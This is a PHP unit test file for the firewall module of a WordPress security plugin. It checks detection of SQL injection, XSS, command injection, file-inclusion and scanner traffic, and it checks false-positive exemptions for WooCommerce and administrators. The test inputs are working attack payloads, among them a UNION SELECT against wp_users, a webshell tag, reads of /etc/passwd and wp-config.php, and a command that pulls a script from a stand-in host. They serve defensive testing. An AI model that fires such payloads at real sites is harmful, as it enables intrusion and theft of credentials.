<?php
/**
 * Standalone test: Phase 16 web application firewall.
 * Run: php tests/unit/waf-test.php
 */

error_reporting( E_ALL );

define( 'ABSPATH', '/tmp/' );
$_SERVER['REMOTE_ADDR'] = '203.0.113.10';

require __DIR__ . '/wp-stubs.php';
require __DIR__ . '/wp-admin-stubs.php';
require __DIR__ . '/fake-wpdb.php';
$GLOBALS['wpdb'] = new ABSS_Fake_WPDB();

$failures = 0;
function check( $label, $condition ) {
	global $failures;
	if ( $condition ) {
		echo "PASS  {$label}\n";
	} else {
		$failures++;
		echo "FAIL  {$label}\n";
	}
}

require dirname( __DIR__, 2 ) . '/ab-security-shield.php';
foreach ( $GLOBALS['abss_test_hooks']['plugins_loaded'] as $callback ) {
	$callback();
}

use ABSecurityShield\Settings;
use ABSecurityShield\Waf;
use ABSecurityShield\WeeklyReport;

Settings::ensure_defaults();
$waf = new Waf();

function waf_request( $overrides = array() ) {
	return array_merge(
		array(
			'uri'                => '/',
			'get'                => array(),
			'post'               => array(),
			'user_agent'         => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36',
			'method'             => 'GET',
			'ip'                 => '203.0.113.10',
			'logged_in'          => false,
			'can_manage_options' => false,
		),
		$overrides
	);
}

function waf_get( $value, $key = 'q' ) {
	global $waf;
	return $waf->evaluate( waf_request( array( 'get' => array( $key => $value ) ) ) );
}

// --- Registration and defaults -------------------------------------------
$priorities = array_column( $GLOBALS['abss_test_hook_priorities']['plugins_loaded'], 'priority' );
check( 'WAF inspection hooked at plugins_loaded priority 1', in_array( 1, $priorities, true ) );

// Regression: do_action( 'plugins_loaded' ) passes an empty
// string argument; inspect() must treat it as "real request".
check( 'inspect accepts plugins_loaded empty-string argument', null === $waf->inspect( '' ) );

$defaults = Settings::defaults();
check( 'WAF on by default', true === $defaults['waf_enabled'] );
check( 'WAF monitor mode by default (blocks nothing)', 'monitor' === $defaults['waf_mode'] );
check(
	'all WAF categories on by default',
	$defaults['waf_rule_sqli'] && $defaults['waf_rule_xss'] && $defaults['waf_rule_rce']
		&& $defaults['waf_rule_lfi'] && $defaults['waf_rule_scanner']
);

$clean = Settings::sanitize( array( 'waf_mode' => 'destroy-everything', 'waf_enabled' => '1', 'waf_rule_xss' => 0 ) );
check( 'invalid WAF mode falls back to monitor', 'monitor' === $clean['waf_mode'] );
check( 'WAF booleans sanitised', true === $clean['waf_enabled'] && false === $clean['waf_rule_xss'] );

// --- SQL injection rules ---------------------------------------------------
check( 'sqli union select', 'sqli_union_select' === waf_get( '1 UNION SELECT user_pass FROM wp_users' )['rule'] );
check( 'sqli union/**/select comment trick', null !== waf_get( '1 union/**/select 1,2,3' ) );
check( 'sqli tautology', null !== waf_get( "1' OR 1=1 -- " ) );
check( 'sqli quote tautology', null !== waf_get( "' or 'a'='a" ) );
check( 'sqli sleep', null !== waf_get( '1 AND SLEEP(5)' ) );
check( 'sqli information_schema', null !== waf_get( '1 union select table_name from information_schema.tables' ) );
check( 'sqli stacked query', null !== waf_get( '1; DROP TABLE wp_users' ) );
check( 'sqli double-encoded', null !== waf_get( '%2527%2520UNION%2520SELECT%25201' ) );

// --- XSS rules -------------------------------------------------------------
check( 'xss script tag', 'xss_script_tag' === waf_get( '<script>alert(1)</script>' )['rule'] );
check( 'xss javascript uri', null !== waf_get( 'javascript:alert(document.cookie)' ) );
check( 'xss event handler', null !== waf_get( '<img src=x onerror=alert(1)>' ) );
check( 'xss svg onload', null !== waf_get( '<svg onload=alert(1)>' ) );
check( 'xss entity encoded', null !== waf_get( '&#x3c;script&#x3e;alert(1)' ) );

// --- RCE rules -------------------------------------------------------------
check( 'rce eval', null !== waf_get( 'eval($_POST[x])' ) );
check( 'rce base64_decode', null !== waf_get( 'base64_decode(aGVsbG8=)' ) );
check( 'rce shell metacharacter', null !== waf_get( 'test; cat /etc/passwd' ) );
check( 'rce command substitution', null !== waf_get( '$(curl evil.example/x.sh)' ) );
check( 'rce php tag', null !== waf_get( '<?php system($_GET[c]); ?>' ) );

// --- LFI rules -------------------------------------------------------------
check( 'lfi traversal', null !== waf_get( '../../wp-config.php' ) );
check( 'lfi sensitive file', null !== waf_get( '/etc/passwd' ) );
check( 'lfi wp-config in URI', null !== $waf->evaluate( waf_request( array( 'uri' => '/wp-config.php.bak' ) ) ) );
check( 'lfi php wrapper', null !== waf_get( 'php://filter/convert.base64-encode/resource=index' ) );

// --- Scanner rules ---------------------------------------------------------
$hit = $waf->evaluate( waf_request( array( 'user_agent' => 'sqlmap/1.7.2#stable (https://sqlmap.org)' ) ) );
check( 'scanner sqlmap UA', null !== $hit && 'scanner' === $hit['category'] && 'user_agent' === $hit['source'] );
check( 'scanner nikto UA', null !== $waf->evaluate( waf_request( array( 'user_agent' => 'Mozilla/5.00 (Nikto/2.5.0)' ) ) ) );
check( 'normal browser UA clean', null === $waf->evaluate( waf_request() ) );

// --- Clean traffic passes ----------------------------------------------------
check( 'clean search union jack', null === waf_get( 'union jack t-shirt large' ) );
check( 'clean search select size', null === waf_get( 'please select a size and colour' ) );
check( 'clean comment with bold', null === waf_get( 'I love <b>bold</b> text and JavaScript frameworks' ) );
check( 'clean apostrophe name', null === waf_get( "O'Brien-Smith" ) );
check( 'clean price and punctuation', null === waf_get( 'Total: $19.99 (was $29.99); save 33%!' ) );
check( 'clean product description', null === waf_get( 'Waterproof jacket, sizes S/M/L, ships in 2-3 days' ) );

// --- False-positive safeguards ----------------------------------------------
check(
	'administrator exempt',
	null === $waf->evaluate( waf_request( array( 'logged_in' => true, 'can_manage_options' => true, 'get' => array( 'q' => '<script>alert(1)</script>' ) ) ) )
);

Settings::update( array( 'login_allowlist' => array( '203.0.113.10' ) ) );
check( 'allowlisted IP exempt', null === waf_get( '1 UNION SELECT 1' ) );
Settings::update( array( 'login_allowlist' => array() ) );

check(
	'logged-in admin-ajax exempt (Elementor save)',
	null === $waf->evaluate( waf_request( array(
		'uri'       => '/wp-admin/admin-ajax.php',
		'method'    => 'POST',
		'logged_in' => true,
		'post'      => array( 'action' => 'elementor_ajax', 'data' => '{"settings":"<script>custom code</script> eval(x)"}' ),
	) ) )
);
check(
	'logged-out admin-ajax inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-admin/admin-ajax.php',
		'method' => 'POST',
		'post'   => array( 'action' => 'x', 'q' => '1 UNION SELECT 1' ),
	) ) )
);
check(
	'authenticated REST exempt',
	null === $waf->evaluate( waf_request( array( 'uri' => '/wp-json/wp/v2/posts?search=<script>', 'logged_in' => true ) ) )
);
check(
	'logged-out REST inspected',
	null !== $waf->evaluate( waf_request( array( 'uri' => '/wp-json/wp/v2/posts?search=1%20UNION%20SELECT%201' ) ) )
);
check(
	'WooCommerce wc-ajax checkout fields relaxed',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=checkout',
		'method' => 'POST',
		'post'   => array( 'order_comments' => '<script>gift wrap</script>' ),
	) ) )
);
check(
	'WooCommerce Store API non-checkout fields still inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-json/wc/store/v1/cart/add-item',
		'method' => 'POST',
		'post'   => array( 'note' => '1 UNION SELECT' ),
	) ) )
);
check(
	'WooCommerce checkout address fields pass',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/checkout/',
		'method' => 'POST',
		'post'   => array(
			'woocommerce_checkout_place_order' => '1',
			'order_comments'                   => 'Leave at door; ring bell (eval is my dog name)',
			'billing_first_name'               => "O'Brien",
		),
	) ) )
);
check(
	'password field never scanned',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-login.php',
		'method' => 'POST',
		'post'   => array( 'log' => 'admin', 'pwd' => "x' UNION SELECT <script>eval(1)" ),
	) ) )
);
check(
	'exact nonce fields never scanned',
	null === $waf->evaluate( waf_request( array(
		'method' => 'POST',
		'post'   => array( '_wpnonce' => 'union select', 'woocommerce-login-nonce' => '<script>eval(1)</script>' ),
	) ) )
);

// --- Category toggles and disabled -------------------------------------------
Settings::update( array( 'waf_rule_xss' => false ) );
check( 'disabled category does not match', null === waf_get( '<script>alert(1)</script>' ) );
check( 'other categories still match', null !== waf_get( '1 UNION SELECT 1' ) );
Settings::update( array( 'waf_rule_xss' => true, 'waf_enabled' => false ) );
check( 'WAF disabled matches nothing', null === waf_get( '1 UNION SELECT 1' ) );
Settings::update( array( 'waf_enabled' => true ) );

// --- Bounds -------------------------------------------------------------------
$params = array();
for ( $i = 0; $i < 150; $i++ ) {
	$params[ 'p' . $i ] = 'clean value ' . $i;
}
$params['p149'] = '1 UNION SELECT 1';
check( 'params beyond scan bound not scanned', null === $waf->evaluate( waf_request( array( 'get' => $params ) ) ) );
check( 'attack beyond value length bound not scanned', null === waf_get( str_repeat( 'a', 5000 ) . ' UNION SELECT 1' ) );

// --- Monitor mode: count, log once per IP+rule, allow -------------------------
$GLOBALS['abss_test_transient_store'] = array();
$GLOBALS['wpdb']->tables             = array();
delete_option( Waf::STATS_OPTION );

$attack = waf_request( array(
	'uri'    => '/search/?q=secret-payload',
	'method' => 'POST',
	'post'   => array( 'comment' => '<script>alert(1)</script>', 'pwd' => 'my-real-password' ),
) );

$hit = $waf->inspect( $attack );
check( 'monitor mode returns hit and allows', null !== $hit && 'xss_script_tag' === $hit['rule'] );
check( 'monitor stats counted', 1 === $waf->today_counts()['monitored'] && 0 === $waf->today_counts()['blocked'] );

$log_rows = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
check( 'monitor hit logged once', 1 === count( $log_rows ) && 'waf_monitored' === $log_rows[0]->event_type );
check( 'log contains rule and path only', false !== strpos( $log_rows[0]->description, 'xss_script_tag' ) && false !== strpos( $log_rows[0]->description, '/search/' ) );
check( 'log never contains payload, query or password', false === strpos( $log_rows[0]->description, 'alert' ) && false === strpos( $log_rows[0]->description, 'secret-payload' ) && false === strpos( $log_rows[0]->description, 'my-real-password' ) );

$waf->inspect( $attack );
$log_rows = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
check( 'repeat hit counted but log throttled', 2 === $waf->today_counts()['monitored'] && 1 === count( $log_rows ) );

$waf->inspect( waf_request( array( 'get' => array( 'q' => '1 UNION SELECT 1' ) ) ) );
$log_rows = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
check( 'different rule logs separately', 2 === count( $log_rows ) );

// --- Block mode ----------------------------------------------------------------
Settings::update( array( 'waf_mode' => 'block' ) );
$blocked = false;
try {
	$waf->inspect( waf_request( array( 'uri' => '/x/?q=1', 'get' => array( 'q' => '../../etc/passwd' ) ) ) );
} catch ( ABSS_Test_WP_Die $e ) {
	$blocked = true;
	check( 'block message is generic, no rule details', false === strpos( $e->getMessage(), 'lfi' ) && false === strpos( $e->getMessage(), 'passwd' ) );
}
check( 'block mode dies with 403 path', $blocked );
check( 'blocked stats counted', 1 === $waf->today_counts()['blocked'] );
$log_rows   = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
$last_event = end( $log_rows );
check( 'blocked hit logged as waf_blocked', 'waf_blocked' === $last_event->event_type );
Settings::update( array( 'waf_mode' => 'monitor' ) );

// --- Stats pruning and weekly sums ----------------------------------------------
$old_date = gmdate( 'Y-m-d', time() - ( 40 * DAY_IN_SECONDS ) );
update_option(
	Waf::STATS_OPTION,
	array(
		$old_date               => array( 'monitored' => 9, 'blocked' => 9 ),
		gmdate( 'Y-m-d' )       => array( 'monitored' => 2, 'blocked' => 1 ),
		gmdate( 'Y-m-d', time() - ( 3 * DAY_IN_SECONDS ) ) => array( 'monitored' => 3, 'blocked' => 0 ),
	),
	false
);
$waf->inspect( waf_request( array( 'get' => array( 'q' => '<script>x</script>' ) ) ) );
$stats = $waf->stats();
check( 'stats older than retention pruned', ! isset( $stats[ $old_date ] ) );
$week = $waf->counts_last_days( 7 );
check( 'weekly counts sum last 7 days', 6 === $week['monitored'] && 1 === $week['blocked'] );

// --- Weekly report includes WAF line ---------------------------------------------
$body = ( new WeeklyReport() )->build_body();
check( 'weekly report has WAF section', false !== strpos( $body, 'Web application firewall (last 7 days)' ) );
check( 'weekly report WAF counts honest', false !== strpos( $body, '6 monitored (allowed), 1 blocked' ) );


// --- N1/N3 regressions (2.0.1) ---------------------------------------------
check(
	'wc-ajax append does not bypass URI inspection',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/?wc-ajax=x&id=1%20UNION%20SELECT%20password',
		'get' => array( 'wc-ajax' => 'x', 'id' => '1 UNION SELECT password' ),
	) ) )
);
check(
	'unknown wc-ajax action body inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=evil_action',
		'method' => 'POST',
		'get'    => array( 'wc-ajax' => 'evil_action' ),
		'post'   => array( 'q' => '<script>x</script>' ),
	) ) )
);
check(
	'genuine wc-ajax query string still inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=checkout&id=1%20UNION%20SELECT%201',
		'method' => 'POST',
		'get'    => array( 'wc-ajax' => 'checkout', 'id' => '1 UNION SELECT 1' ),
		'post'   => array( 'order_comments' => 'gift wrap' ),
	) ) )
);
check(
	'search phrase union select not blocked (s param SQLi exempt)',
	null === $waf->evaluate( waf_request( array(
		'uri' => '/?s=union+select+tutorial',
		'get' => array( 's' => 'union select tutorial' ),
	) ) )
);
check(
	'search param still XSS inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/?s=%3Cscript%3E',
		'get' => array( 's' => '<script>alert(1)</script>' ),
	) ) )
);
check(
	'non-search union select still hits',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/?q=union+select+tutorial',
		'get' => array( 'q' => 'union select tutorial' ),
	) ) )
);

// --- 2.0.2 regressions: field-level WooCommerce relief only ----------------
check(
	'add-to-cart field does not exempt other POST fields',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/product/test/',
		'method' => 'POST',
		'post'   => array( 'add-to-cart' => '123', 'q' => '1 UNION SELECT password' ),
	) ) )
);
check(
	'checkout nonce field does not exempt RCE in other field',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/anything/',
		'method' => 'POST',
		'post'   => array( 'woocommerce_checkout_place_order' => '1', 'x' => 'eval($_POST[y])' ),
	) ) )
);
check(
	'known wc-ajax action does not exempt other POST fields',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=checkout',
		'method' => 'POST',
		'get'    => array( 'wc-ajax' => 'checkout' ),
		'post'   => array( 'billing_first_name' => "O'Brien", 'evil' => '../../etc/passwd' ),
	) ) )
);
check(
	'cart path does not exempt other POST fields',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/cart/',
		'method' => 'POST',
		'post'   => array( 'woocommerce_cart_nonce' => 'abc', 'evil' => '<script>x</script>' ),
	) ) )
);
check(
	'genuine checkout with apostrophes and symbols passes',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/checkout/',
		'method' => 'POST',
		'post'   => array(
			'woocommerce_checkout_place_order' => '1',
			'billing_first_name'               => "O'Brien",
			'billing_address_1'                => "12 St. Mary's Road; Apt #4 (rear)",
			'shipping_company'                 => 'Smith & Sons; Ltd',
			'order_comments'                   => "Please knock; don't ring -- baby sleeping (gift)",
		),
	) ) )
);
check(
	'RCE inside relaxed checkout field still caught',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/checkout/',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => 'eval($_POST[x])' ),
	) ) )
);
check(
	'substring wp-json/wc path earns no relief',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/anything/wp-json/wc/store/v1/items',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => "x' UNION SELECT password -- " ),
	) ) )
);
check(
	'anchored Store API route gets field relief',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-json/wc/store/v1/checkout',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => "O'Brien", 'order_comments' => "don't ring; knock" ),
	) ) )
);
check(
	'rest_route WooCommerce route gets field relief',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/?rest_route=/wc/store/v1/checkout',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/wc/store/v1/checkout' ),
		'post'   => array( 'billing_first_name' => "O'Brien" ),
	) ) )
);
check(
	'rest_route attack in other field caught',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?rest_route=/wc/store/v1/checkout',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/wc/store/v1/checkout' ),
		'post'   => array( 'evil' => '1 UNION SELECT password' ),
	) ) )
);
check(
	'POST field named s gets no search exemption',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/',
		'method' => 'POST',
		'post'   => array( 's' => 'union select tutorial' ),
	) ) )
);
check(
	'admin GET search gets no search exemption',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/wp-admin/edit.php?s=union+select+tutorial',
		'get' => array( 's' => 'union select tutorial' ),
	) ) )
);

// 2.1.1: sensitive-field skip is exact-name only.
foreach ( array( 'author', 'auth_token_evil', 'passage', 'tokenize', 'secret_note', 'api_key_evil' ) as $field ) {
	check(
		"field {$field} is inspected",
		null !== $waf->evaluate( waf_request( array(
			'uri'    => '/wp-comments-post.php',
			'method' => 'POST',
			'post'   => array( $field => '<script>alert(1)</script>' ),
		) ) )
	);
}
check(
	'real password field still never scanned',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-login.php',
		'method' => 'POST',
		'post'   => array( 'log' => 'admin', 'pwd' => "P@ss' UNION SELECT <script>" ),
	) ) )
);


echo $failures ? "\n{$failures} failure(s)\n" : "\nAll WAF tests passed.\n";
exit( $failures ? 1 : 0 );
